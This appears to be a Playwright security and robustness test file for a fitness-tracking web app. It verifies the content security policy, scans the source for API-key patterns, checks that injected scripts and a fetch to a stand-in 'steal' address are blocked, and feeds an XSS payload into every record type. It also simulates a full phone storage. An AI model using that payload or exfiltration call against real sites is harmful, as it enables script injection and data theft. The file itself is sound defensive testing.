/* Phase 14: what the page may load and talk to, and what happens with hostile or broken data. Everything outside is faked; no real account is touched. */
const { test, expect } = require('@playwright/test'), { pass, fake } = require('./time'), fs = require('fs'), path = require('path'), crypto = require('crypto');
const ROOT = path.join(__dirname, '..'), read = f => fs.readFileSync(path.join(ROOT, f), 'utf8'), T = '2026-12-23', EVIL = '"><img src=x onerror="window.hacked=1"><script>window.hacked=1</script>';
const stored = (page, k) => page.evaluate(k => JSON.parse(localStorage.getItem('forge_' + k)), k);
async function open(page, store = {}, hash = '') {
  await fake(page, 'install', { time: new Date(T + 'T08:00:00') }); await page.addInitScript(() => { window.broke = []; document.addEventListener('securitypolicyviolation', e => window.broke.push(e.violatedDirective + ' ' + e.blockedURI)); });
  await page.addInitScript(s => { if (localStorage.getItem('t')) return; localStorage.setItem('t', '1'); localStorage.setItem('forge_welcomed', '1'); for (const k in s) localStorage.setItem('forge_' + k, typeof s[k] === 'string' ? s[k] : JSON.stringify(s[k])); }, { cloud_config: { noHome: true }, program: { week: 12, from: '2026-12-21' }, ...store });
  await page.goto('./' + hash); await pass(page, 5000); await expect(page.locator('#forgeLoader')).toHaveCount(0, { timeout: 20000 });
}
const VIEWS = ['today', 'train', 'fuel', 'progress', 'health', 'more', 'plan', 'log', 'whoop', 'sync', 'waist'];
const tour = async page => { for (const v of VIEWS) { await page.evaluate(v => { location.hash = v; }, v); await pass(page, 1200); } };

test('policy: every inline script has its fingerprint, and no key is in the code', async ({}, info) => {
  test.skip(info.project.name !== 'mobile'); const html = read('index.html'), csp = html.match(/Content-Security-Policy" content="([^"]+)"/)[1];
  for (const m of html.matchAll(/<script>([\s\S]*?)<\/script>/g)) expect(csp, 'an inline script changed: update script-src').toContain(`'sha256-${crypto.createHash('sha256').update(m[1]).digest('base64')}'`);
  expect(csp.match(/script-src[^;]*/)[0]).not.toMatch(/unsafe-inline|'unsafe-eval'|\*/); for (const m of html.matchAll(/<script src="https:[^>]+>/g)) expect(m[0]).toMatch(/integrity="sha384-/); expect(html.match(/ on(click|error|load)="/)).toBeNull();
  for (const f of fs.readdirSync(ROOT).filter(f => /\.(js|html|json|css)$/.test(f))) expect(read(f).match(/AIza[\w-]{30,}|gsk_\w{30,}|sk-ant-[\w-]{20,}|sb_secret_\w{12,}|eyJ[\w-]{60,}/), f).toBeNull();
});
test('policy: the whole app works inside it, and an injected script or a strange address is stopped', async ({ page }) => {
  await open(page); await tour(page); expect(await page.evaluate(() => window.broke)).toEqual([]);
  const got = await page.evaluate(async () => { const s = document.createElement('script'); s.textContent = 'window.hacked=1'; document.head.append(s); let sent = true; try { await fetch('https://example.com/steal'); } catch { sent = false; } return [window.hacked, sent]; }); expect(got).toEqual([undefined, false]);
});
test('typed or synced text is never run: hostile names in every kind of record', async ({ page }) => {
  await open(page, { workout: [{ date: T, session: EVIL, exercise: EVIL, weight: 40, sets: 2, reps: EVIL, id: 1 }, { date: '2026-12-15', session: 'Upper A (Push)', exercise: 'Pec Deck Fly', weight: EVIL, sets: EVIL, reps: '8,8', id: 2 }], body: [{ date: T, weight: EVIL, waist: EVIL, id: 3 }, { date: '2026-12-10', weight: 101, id: 4 }], sessions: [{ date: T, id: EVIL, name: EVIL, secs: EVIL, sets: EVIL, vol: EVIL }], foods: { 'x': { name: EVIL, kcal: 1, p: 1 } }, fuel: { [T]: { meals: [], extra: [{ id: 'a1', n: EVIL, q: EVIL, kcal: 100, p: 5 }] } }, health: [{ id: 'h1', type: 'rx', date: T, title: EVIL, doctor: EVIL, note: EVIL, meds: [{ id: 'm1', name: EVIL, dose: EVIL }] }], program: { week: 12, from: '2026-12-21', supps: [{ id: 's1', n: EVIL, d: EVIL }] } });
  await tour(page); expect(await page.evaluate(() => [window.hacked, document.querySelectorAll('img[src="x"]').length, window.broke])).toEqual([undefined, 0, []]);
});
/* fills the phone's storage to the last few letters */
const fill = page => page.evaluate(() => { let s = 'x'.repeat(1 << 20), i = 0; while (s.length) { try { localStorage.setItem('zz' + i++, s); } catch { s = s.slice(0, s.length >> 1); } } });
test('a full phone: finishing never loses the workout, and it saves once there is space', async ({ page }) => {
  await open(page, {}, '#train'); await page.locator('[data-pick="upper-a"]').first().click(); await page.locator('[data-start]:visible').first().click(); await pass(page, 4000);
  await page.evaluate(() => { const a = JSON.parse(localStorage.getItem('forge_active')); a.ex.forEach(x => x.sets.forEach(s => Object.assign(s, { done: 1, w: 40, r: 8 }))); localStorage.setItem('forge_active', JSON.stringify(a)); }); await page.reload(); await pass(page, 5000); await page.locator('[data-resume]:visible, [data-start]:visible').first().click(); await pass(page, 4000);
  const sets = await page.evaluate(() => JSON.parse(localStorage.getItem('forge_active')).ex.length); await page.evaluate(() => { localStorage.setItem('forge_pad', 'x'); }); await fill(page);
  /* even the room its own copy takes is gone, so nothing fits */
  await page.evaluate(() => { const o = Storage.prototype.setItem; window.free = () => { Storage.prototype.setItem = o; Object.keys(localStorage).filter(k => k.startsWith('zz')).forEach(k => localStorage.removeItem(k)); }; Storage.prototype.setItem = function (k, v) { if (k === 'forge_workout') throw new DOMException('full', 'QuotaExceededError'); return o.call(this, k, v); }; });
  await page.locator('#fxPlayer [data-px="finish"]:visible').first().click(); const end = async () => { await page.locator('[data-px="save"]:visible').click(); await pass(page, 1500); };
  await end(); await expect(page.locator('#toast')).toContainText('phone is full'); expect((await stored(page, 'active')).ex).toHaveLength(sets); expect(await stored(page, 'workout')).toBeNull();
  await page.evaluate(() => window.free()); await end(); await expect(page.locator('.px-done')).toBeVisible(); expect((await stored(page, 'workout')).length).toBe(sets); expect(await stored(page, 'active')).toBeNull();
});
